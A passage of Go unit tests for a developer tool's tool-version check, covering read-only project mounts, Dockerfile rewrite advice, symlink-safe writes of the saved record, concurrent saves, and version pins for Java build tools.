			if out, code := checkToolsJSON(t, a); code != 0 || !out.OK {
				t.Fatalf("check: code %d, %+v", code, out)
			}
			if shown := a.currentToolCheck(repo); shown == nil || shown.Image.Name != filteredImage {
				t.Fatalf("the saved filtered result is not shown: %+v", shown)
			}
			tc.change(t, repo, fake)
			if got := a.currentToolCheck(repo); (got != nil) != tc.kept {
				t.Fatalf("after %q tool_check shown=%v, want %v", tc.name, got != nil, tc.kept)
			}
		})
	}
}

func TestCheckToolsUsesReadOnlyProject(t *testing.T) {
	repo := t.TempDir()
	spec := toolSpec(t.Context(), repo)
	if spec.Repo != repo || !spec.RepoReadOnly || spec.AgentCommand || !spec.Batch || !slices.Equal(spec.Cmd, []string{"sh", toolCheckScript}) {
		t.Fatal("version probes need the actual project on a read-only mount")
	}
}

// Two checks of one project may finish together: each save succeeds and the record is always whole.
// The recipe a co:op before this one wrote is not the project's own Dockerfile, so a missing tool is
// pinned and the file written again. An edit makes it the project's.
func TestCheckToolsRewritesTheDockerfileAnEarlierVersionWrote(t *testing.T) {
	recipes, err := filepath.Glob("../scaffold/testdata/oldrecipe/*")
	if err != nil || len(recipes) == 0 {
		t.Fatalf("recipes = %v, %v", recipes, err)
	}
	recipe := readHostFileFixture(t, recipes[0])
	const earlier = "An earlier co:op wrote .agent/Dockerfile."
	rewrite := []string{"rm .agent/Dockerfile", "coop init --stack asdf", "coop build"}
	for name, tc := range map[string]struct {
		tools, dockerfile string
		want              toolRowJSON // what fill decides
	}{
		"to pin": {"jq 1.7\n", recipe, toolRowJSON{Reason: earlier, Pins: []string{"golang 1.24.0"},
			Next: append([]string{`echo "golang 1.24.0" >> .tool-versions`}, rewrite...)}},
		"pinned":         {"golang 1.24.0\n", recipe, toolRowJSON{Reason: earlier, Next: rewrite}},
		"a line to edit": {"jq 1.7\ngolang system\n", recipe, toolRowJSON{Reason: `In .tool-versions, change "golang system" to "golang 1.24.0". ` + earlier, Next: rewrite}},
		"edited":         {"jq 1.7\n", recipe + "RUN true\n", toolRowJSON{Dockerfile: ".agent/Dockerfile", Next: []string{"coop build"}}},
	} {
		fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 127 \n"}
		a, _ := toolProject(t, fake, map[string]string{"go.mod": goAndNode["go.mod"], ".tool-versions": tc.tools, ".agent/Dockerfile": tc.dockerfile})
		out, _ := checkToolsJSON(t, a)
		row := rowOf(t, out, "go")
		if row.Reason != tc.want.Reason || row.Option != "" || row.Dockerfile != tc.want.Dockerfile || !slices.Equal(row.Pins, tc.want.Pins) || !slices.Equal(row.Next, tc.want.Next) {
			t.Errorf("%s: row = %+v, want %+v", name, row, tc.want)
		}
	}
}

// The record goes into the folder that was opened, not into whatever has its name when it is written.
func TestWriteToolCheckStaysInTheOpenedFolder(t *testing.T) {
	folder, elsewhere := filepath.Join(t.TempDir(), "tool-check"), t.TempDir()
	if err := os.Mkdir(folder, 0o700); err != nil {
		t.Fatal(err)
	}
	root, err := os.OpenRoot(folder)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	if err := os.Rename(folder, folder+"-moved"); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(elsewhere, folder); err != nil {
		t.Fatal(err)
	}
	if err := writeToolCheck(root, []byte("{}\n")); err != nil {
		t.Fatal(err)
	}
	if entries, err := os.ReadDir(elsewhere); err != nil || len(entries) != 0 {
		t.Errorf("the write followed the name: %v (%v)", entries, err)
	}
	if entries, err := os.ReadDir(folder + "-moved"); err != nil || len(entries) != 1 || entries[0].Name() != toolCheckFile {
		t.Errorf("the opened folder holds %v (%v)", entries, err)
	}
}

func TestSaveToolCheckTogether(t *testing.T) {
	repo := t.TempDir()
	var wg sync.WaitGroup
	for i := range 8 {
		wg.Go(func() {
			for range 5 {
				if err := saveToolCheck(repo, savedToolCheck{Image: strings.Repeat("x", 1000*(i+1)), Result: &toolCheckJSON{Version: 1}}); err != nil {
					t.Errorf("save: %v", err)
				}
			}
		})
	}
	wg.Wait()
	root, err := forkspace.OpenStateRoot(repo, toolCheckFolder, false)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	data, err := root.ReadFile(toolCheckFile)
	if err != nil {
		t.Fatal(err)
	}
	if saved := (savedToolCheck{}); json.Unmarshal(data, &saved) != nil || saved.Result == nil {
		t.Errorf("the record is not whole: %.80q", data)
	}
	if entries, err := os.ReadDir(root.Name()); err != nil || len(entries) != 1 {
		t.Errorf("left in the folder: %v (%v)", entries, err)
	}
}

func TestCheckToolsBuildToolPins(t *testing.T) {
	repo := t.TempDir()
	writeSetupFile(t, repo, "pom.xml", "<project/>")
	writeSetupFile(t, repo, "build.gradle", "")
	a := &app{cfg: &config.Config{}}
	advice := a.toolAdvice(repo, ".agent/Dockerfile", "coop build")
	for _, name := range []string{"Java", "Gradle", "Maven"} {
		row := toolRowJSON{Name: name}
		advice.fill(&row)
		if !slices.Equal(row.Pins, []string{strings.ToLower(name) + " <version>"}) {
			t.Errorf("%s pins: %v", name, row.Pins)
		}
	}
}
